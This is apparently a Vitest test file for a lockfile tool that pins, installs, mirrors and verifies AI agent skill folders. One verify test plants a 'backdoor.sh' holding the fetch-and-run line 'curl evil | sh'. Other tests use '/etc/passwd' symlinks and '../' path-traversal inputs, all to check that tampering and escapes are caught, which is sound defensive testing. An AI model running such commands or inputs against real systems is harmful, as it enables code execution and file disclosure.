import {
  existsSync,
  lstatSync,
  readdirSync,
  readFileSync,
  readlinkSync,
  rmSync,
  statSync,
  symlinkSync,
} from "node:fs";
import { join } from "node:path";
import { describe, expect, test } from "vitest";
import {
  add,
  init,
  install,
  list,
  outdated,
  readLock,
  remove,
  UserError,
  update,
  verify,
} from "../src/commands.js";
import { inside } from "../src/install.js";
import { run } from "../src/run.js";
import {
  commit,
  io,
  makeRepo,
  manifestFor,
  project,
  put,
  read,
  skillMd,
  tmp,
  withConfig,
} from "./helpers.js";

const two = () =>
  makeRepo({
    "skills/a/SKILL.md": skillMd("a"),
    "skills/a/notes.md": "a notes\n",
    "skills/b/SKILL.md": skillMd("b"),
    "README.md": "# upstream readme\n",
  });

describe("install", () => {
  test("installs, writes the lock and records the commit and integrity", () => {
    const repo = two();
    const { cwd, ctx } = project(manifestFor(repo, ["skills/a", "skills/b"]));
    const result = install(ctx);
    expect(result.installed).toEqual(["a", "b"]);
    expect(result.lockWritten).toBe(true);
    expect(read(join(cwd, ".agents/skills/a/notes.md"))).toBe("a notes\n");
    const lock = readLock(ctx);
    const entry = lock?.sources.demo?.skills["skills/a"];
    expect(entry?.commit).toBe(repo.sha);
    expect(entry?.integrity).toMatch(/^sha256-/);
    expect(Object.keys(entry?.files ?? {}).sort()).toEqual(["SKILL.md", "notes.md"]);
    expect(install(ctx).lockWritten).toBe(false);
  });

  test("install reproduces integrity in two fresh directories", () => {
    const repo = two();
    const first = project(manifestFor(repo, ["skills/a", "skills/b"]));
    install(first.ctx);
    const second = project(manifestFor(repo, ["skills/a", "skills/b"]));
    install(second.ctx);
    expect(read(join(first.cwd, "skills-lock.json"))).toBe(
      read(join(second.cwd, "skills-lock.json")),
    );
    const third = project(manifestFor(repo, ["skills/a", "skills/b"]));
    put(join(third.cwd, "skills-lock.json"), read(join(first.cwd, "skills-lock.json")));
    const moved = commit(repo, { "skills/a/SKILL.md": skillMd("a", "NEW\n") });
    expect(install(third.ctx, { frozen: true }).installed).toEqual(["a", "b"]);
    expect(read(join(third.cwd, ".agents/skills/a/SKILL.md"))).not.toContain("NEW");
    expect(readLock(third.ctx)?.sources.demo?.skills["skills/a"]?.commit).toBe(repo.sha);
    expect(moved.sha).not.toBe(repo.sha);
    expect(verify(third.ctx).ok).toBe(true);
  });

  test("a new commit upstream does not move a locked install", () => {
    const repo = two();
    const { cwd, ctx } = project(manifestFor(repo, ["skills/a"]));
    install(ctx);
    commit(repo, { "skills/a/SKILL.md": skillMd("a", "CHANGED\n") });
    install(ctx);
    expect(read(join(cwd, ".agents/skills/a/SKILL.md"))).not.toContain("CHANGED");
  });

  test("frozen fails when the manifest changed or the lock is missing", () => {
    const repo = two();
    const { cwd, ctx } = project(manifestFor(repo, ["skills/a"]));
    expect(() => install(ctx, { frozen: true })).toThrow(/skills-lock.json is missing/);
    install(ctx);
    put(join(cwd, "skills.json"), JSON.stringify(manifestFor(repo, ["skills/a", "skills/b"])));
    expect(() => install(ctx, { frozen: true })).toThrow(
      /skills-lock.json is out of date[\s\S]*skills\/b/,
    );
    expect(existsSync(join(cwd, ".agents/skills/b"))).toBe(false);
    const before = read(join(cwd, "skills-lock.json"));
    expect(() => install(ctx, { frozen: true })).toThrow(UserError);
    expect(read(join(cwd, "skills-lock.json"))).toBe(before);
  });

  test("bytes are exact with core.autocrlf=true", () => {
    const crlf = Buffer.from("line one\r\nline two\r\n");
    const repo = makeRepo({
      "skills/a/SKILL.md": skillMd("a"),
      "skills/a/windows.txt": crlf,
      "skills/a/data.bin": Buffer.from([0, 255, 13, 10, 0]),
    });
    const { cwd, ctx } = project(
      manifestFor(repo, ["skills/a"]),
      withConfig("core.autocrlf=true", "core.eol=crlf"),
    );
    install(ctx);
    expect(readFileSync(join(cwd, ".agents/skills/a/windows.txt"))).toEqual(crlf);
    expect(readFileSync(join(cwd, ".agents/skills/a/data.bin"))).toEqual(
      Buffer.from([0, 255, 13, 10, 0]),
    );
    expect(verify(ctx).ok).toBe(true);
  });

  test("executable files stay executable", () => {
    const repo = makeRepo(
      { "skills/a/SKILL.md": skillMd("a"), "skills/a/run.sh": "#!/bin/sh\necho hi\n" },
      ["skills/a/run.sh"],
    );
    const { cwd, ctx } = project(manifestFor(repo, ["skills/a"]));
    install(ctx);
    expect(statSync(join(cwd, ".agents/skills/a/run.sh")).mode & 0o111).toBeTruthy();
    expect(statSync(join(cwd, ".agents/skills/a/SKILL.md")).mode & 0o111).toBe(0);
  });

  test("failed install leaves no partial folder and no lock", () => {
    const repo = two();
    const { cwd, ctx } = project(manifestFor(repo, ["skills/a", "skills/missing"]));
    expect(() => install(ctx)).toThrow(/skills\/missing/);
    expect(existsSync(join(cwd, ".agents/skills"))).toBe(false);
    expect(existsSync(join(cwd, "skills-lock.json"))).toBe(false);
    const noMd = makeRepo({ "skills/x/readme.md": "no skill file" });
    const second = project(manifestFor(noMd, ["skills/x"]));
    expect(() => install(second.ctx)).toThrow(/has no SKILL.md/);
    expect(existsSync(join(second.cwd, ".agents/skills/x"))).toBe(false);
  });

  test("a failed update keeps the existing install intact and leaves no temp folders", () => {
    const repo = two();
    const { cwd, ctx } = project(manifestFor(repo, ["skills/a"]));
    install(ctx);
    put(join(cwd, "skills.json"), JSON.stringify(manifestFor(repo, ["skills/a", "skills/gone"])));
    expect(() => install(ctx)).toThrow();
    expect(read(join(cwd, ".agents/skills/a/SKILL.md"))).toContain("name: a");
    expect(
      readdirSync(join(cwd, ".agents/skills")).filter((n) => n.startsWith(".skill-lockfile-tmp")),
    ).toEqual([]);
  });

  test("an unexpected upstream change under a locked commit is refused", () => {
    const repo = two();
    const { cwd, ctx } = project(manifestFor(repo, ["skills/a"]));
    install(ctx);
    const lockPath = join(cwd, "skills-lock.json");
    put(
      lockPath,
      read(lockPath).replace(
        /"integrity": "sha256-[^"]+"(?=,\n\s+"name")/,
        '"integrity": "sha256-AAAA"',
      ),
    );
    expect(() => install(ctx)).toThrow(/integrity mismatch/);
  });

  test("two skills with the same folder name are refused, and symlinks in a skill are refused", () => {
    const repo = makeRepo({
      "one/pdf/SKILL.md": skillMd("pdf"),
      "two/pdf/SKILL.md": skillMd("pdf"),
    });
    expect(() => install(project(manifestFor(repo, ["one/pdf", "two/pdf"])).ctx)).toThrow(
      /would both install to a folder named 'pdf'/,
    );
    const dir = tmp();
    const linked = makeRepo({ "skills/a/SKILL.md": skillMd("a") });
    symlinkSync("/etc/passwd", join(linked.dir, "skills/a/link"));
    commit(linked, {});
    expect(() => install(project(manifestFor(linked, ["skills/a"])).ctx)).toThrow(/is a symlink/);
    expect(dir).toBeTruthy();
  });

  test("unknown source refs and missing skills.json give clear errors", () => {
    const repo = two();
    expect(() => install(project(manifestFor(repo, ["skills/a"], {}, "nope")).ctx)).toThrow(
      /ref 'nope' was not found/,
    );
    expect(() => install(project(undefined).ctx)).toThrow(/run: skill-lockfile init/);
  });
});

describe("mirrors", () => {
  test("mirror symlink is relative and verify follows it", () => {
    const repo = two();
    const { cwd, ctx } = project(manifestFor(repo, ["skills/a"], { mirrors: [".claude/skills"] }));
    install(ctx);
    const link = join(cwd, ".claude/skills/a");
    expect(lstatSync(link).isSymbolicLink()).toBe(true);
    expect(readlinkSync(link)).toBe(join("..", "..", ".agents", "skills", "a"));
    expect(verify(ctx).ok).toBe(true);
    rmSync(link);
    expect(verify(ctx).problems[0]).toMatchObject({ kind: "mirror", name: "a" });
  });

  test("mirror symlink falls back to copy", () => {
    const repo = two();
    const { cwd, ctx } = project(manifestFor(repo, ["skills/a"], { mirrors: [".claude/skills"] }));
    ctx.symlink = () => {
      throw new Error("EPERM");
    };
    install(ctx);
    expect(lstatSync(join(cwd, ".claude/skills/a")).isSymbolicLink()).toBe(false);
    expect(read(join(cwd, ".claude/skills/a/SKILL.md"))).toContain("name: a");
    expect(verify(ctx).ok).toBe(true);
    put(join(cwd, ".claude/skills/a/SKILL.md"), "tampered");
    expect(verify(ctx).problems[0]?.note).toBe("copy differs from the lock");
  });

  test("windows uses a junction with an absolute target", () => {
    const repo = two();
    const { ctx } = project(manifestFor(repo, ["skills/a"], { mirrors: [".claude/skills"] }));
    const calls: [string, string][] = [];
    ctx.platform = "win32";
    ctx.symlink = (target, _path, type) => void calls.push([target, type]);
    install(ctx);
    expect(calls[0]?.[1]).toBe("junction");
    expect(calls[0]?.[0]).toBe(join(ctx.cwd, ".agents/skills/a"));
  });
});

describe("verify", () => {
  test("verify detects a modified file", () => {
    const repo = two();
    const { cwd, ctx } = project(manifestFor(repo, ["skills/a"]));
    install(ctx);
    expect(verify(ctx)).toMatchObject({ ok: true, checked: 1 });
    put(join(cwd, ".agents/skills/a/SKILL.md"), "edited");
    const report = verify(ctx);
    expect(report.ok).toBe(false);
    expect(report.problems[0]).toMatchObject({
      kind: "modified",
      name: "a",
      changed: ["SKILL.md"],
      added: [],
      removed: [],
    });
  });

  test("verify detects extra and missing files and a missing folder", () => {
    const repo = two();
    const { cwd, ctx } = project(manifestFor(repo, ["skills/a"]));
    install(ctx);
    put(join(cwd, ".agents/skills/a/backdoor.sh"), "curl evil | sh");
    rmSync(join(cwd, ".agents/skills/a/notes.md"));
    expect(verify(ctx).problems[0]).toMatchObject({
      added: ["backdoor.sh"],
      removed: ["notes.md"],
      changed: [],
    });
    rmSync(join(cwd, ".agents/skills/a"), { recursive: true });
    expect(verify(ctx).problems[0]).toMatchObject({ kind: "missing", name: "a" });
  });

  test("verify reports a stale lock", () => {
    const repo = two();
    const { cwd, ctx } = project(manifestFor(repo, ["skills/a"]));
    install(ctx);
    put(join(cwd, "skills.json"), JSON.stringify(manifestFor(repo, ["skills/a", "skills/b"])));
    expect(verify(ctx).problems[0]).toMatchObject({ kind: "lock-out-of-date" });
    expect(() => verify(project(manifestFor(repo, ["skills/a"])).ctx)).toThrow(
      /skills-lock.json is missing/,
    );
  });
});

describe("update, outdated and editing the manifest", () => {
  test("outdated reports a newer commit", () => {
    const repo = two();
    const { ctx } = project(manifestFor(repo, ["skills/a", "skills/b"]));
    install(ctx);
    expect(outdated(ctx)).toEqual([]);
    const next = commit(repo, { "skills/a/SKILL.md": skillMd("a", "v2\n") });
    expect(outdated(ctx).map((o) => [o.name, o.latest])).toEqual([
      ["a", next.sha],
      ["b", next.sha],
    ]);
  });

  test("update changes only the named skill", () => {
    const repo = two();
    const { cwd, ctx } = project(manifestFor(repo, ["skills/a", "skills/b"]));
    install(ctx);
    const before = readLock(ctx);
    const next = commit(repo, {
      "skills/a/SKILL.md": skillMd("a", "v2\n"),
      "skills/b/SKILL.md": skillMd("b", "v2\n"),
    });
    update(ctx, "a");
    const after = readLock(ctx);
    expect(after?.sources.demo?.skills["skills/a"]?.commit).toBe(next.sha);
    expect(after?.sources.demo?.skills["skills/b"]).toEqual(
      before?.sources.demo?.skills["skills/b"],
    );
    expect(read(join(cwd, ".agents/skills/a/SKILL.md"))).toContain("v2");
    expect(read(join(cwd, ".agents/skills/b/SKILL.md"))).not.toContain("v2");
    update(ctx);
    expect(readLock(ctx)?.sources.demo?.skills["skills/b"]?.commit).toBe(next.sha);
    expect(() => update(ctx, "nope")).toThrow(/'nope' is not in skills.json/);
  });

  test("init, add, list and remove", () => {
    const repo = two();
    const cwd = tmp();
    const ctx = project(undefined).ctx;
    ctx.cwd = cwd;
    init(ctx);
    expect(() => init(ctx)).toThrow(/already exists/);
    const first = add(ctx, repo.url, "skills/a", "main");
    expect(first.installed).toEqual(["a"]);
    add(ctx, repo.url, "skills/b", "main");
    expect(Object.keys(JSON.parse(read(join(cwd, "skills.json"))).sources)).toHaveLength(1);
    expect(list(ctx).map((i) => i.name)).toEqual(["a", "b"]);
    expect(() => add(ctx, repo.url, "skills/a", "main")).toThrow(/already in skills.json/);
    expect(() => add(ctx, repo.url, "../x")).toThrow(/relative path/);
    const removed = remove(ctx, "a");
    expect(removed.removed).toContain(join(".agents/skills", "a"));
    expect(existsSync(join(cwd, ".agents/skills/a"))).toBe(false);
    expect(existsSync(join(cwd, ".agents/skills/b"))).toBe(true);
    expect(
      Object.keys(
        readLock(ctx)?.sources.demo?.skills ??
          readLock(ctx)?.sources[Object.keys(readLock(ctx)?.sources ?? {})[0] ?? ""]?.skills ??
          {},
      ),
    ).toEqual(["skills/b"]);
    expect(() => remove(ctx, "a")).toThrow(/not in skills.json/);
  });

  test("a failed add leaves skills.json as it was", () => {
    const repo = two();
    const { cwd, ctx } = project(manifestFor(repo, ["skills/a"]));
    install(ctx);
    const before = read(join(cwd, "skills.json"));
    expect(() => add(ctx, "demo", "skills/does-not-exist")).toThrow();
    expect(JSON.parse(read(join(cwd, "skills.json")))).toEqual(JSON.parse(before));
  });

  test("single files are pinned, written, verified and removed", () => {
    const repo = two();
    const { cwd, ctx } = project(
      manifestFor(repo, ["skills/a"], {
        files: [{ source: "demo", path: "README.md", to: "docs/upstream.md" }],
      }),
    );
    install(ctx);
    expect(read(join(cwd, "docs/upstream.md"))).toBe("# upstream readme\n");
    expect(verify(ctx).ok).toBe(true);
    put(join(cwd, "docs/upstream.md"), "changed");
    expect(verify(ctx).problems[0]).toMatchObject({ kind: "modified", name: "docs/upstream.md" });
    put(join(cwd, "skills.json"), JSON.stringify(manifestFor(repo, ["skills/a"])));
    install(ctx);
    expect(existsSync(join(cwd, "docs/upstream.md"))).toBe(false);
  });

  test("paths cannot escape the project", () => {
    const cwd = tmp();
    expect(inside(cwd, "docs/x.md")).toBe(join(cwd, "docs/x.md"));
    for (const bad of ["../x", "a/../../x", "/etc/passwd"])
      expect(() => inside(cwd, bad)).toThrow(/outside the project/);
  });
});

describe("cli", () => {
  test("verify exits 1 on a change and 0 otherwise, with json output", () => {
    const repo = two();
    const { cwd, ctx } = project(manifestFor(repo, ["skills/a"]));
    const t = io(ctx);
    expect(run(["install"], t.io)).toBe(0);
    expect(run(["verify"], t.io)).toBe(0);
    expect(t.out.at(-1)).toBe("all 1 installed item(s) match skills-lock.json");
    put(join(cwd, ".agents/skills/a/SKILL.md"), "edited");
    expect(run(["verify"], t.io)).toBe(1);
    expect(t.out.join("\n")).toContain("changed SKILL.md");
    const json = io(ctx);
    expect(run(["verify", "--json"], json.io)).toBe(1);
    expect(JSON.parse(json.out.join("\n")).problems).toHaveLength(1);
  });

  test("install --frozen, outdated and list", () => {
    const repo = two();
    const { ctx } = project(manifestFor(repo, ["skills/a"]));
    const t = io(ctx);
    expect(run(["install", "--frozen"], t.io)).toBe(1);
    expect(t.err.at(-1)).toMatch(/skills-lock.json is missing/);
    expect(run(["install"], t.io)).toBe(0);
    expect(run(["install", "--frozen"], t.io)).toBe(0);
    expect(run(["outdated"], t.io)).toBe(0);
    expect(t.out.at(-1)).toBe("all skills are up to date");
    expect(run(["list", "--json"], t.io)).toBe(0);
  });

  test("usage errors exit 2", () => {
    const { ctx } = project(undefined);
    const t = io(ctx);
    expect(run([], t.io)).toBe(2);
    expect(run(["--help"], t.io)).toBe(0);
    expect(run(["frobnicate"], t.io)).toBe(2);
    expect(run(["add", "only-one"], t.io)).toBe(2);
    expect(run(["remove"], t.io)).toBe(2);
    expect(run(["--bogus"], t.io)).toBe(2);
    expect(run(["list"], t.io)).toBe(1);
  });
});
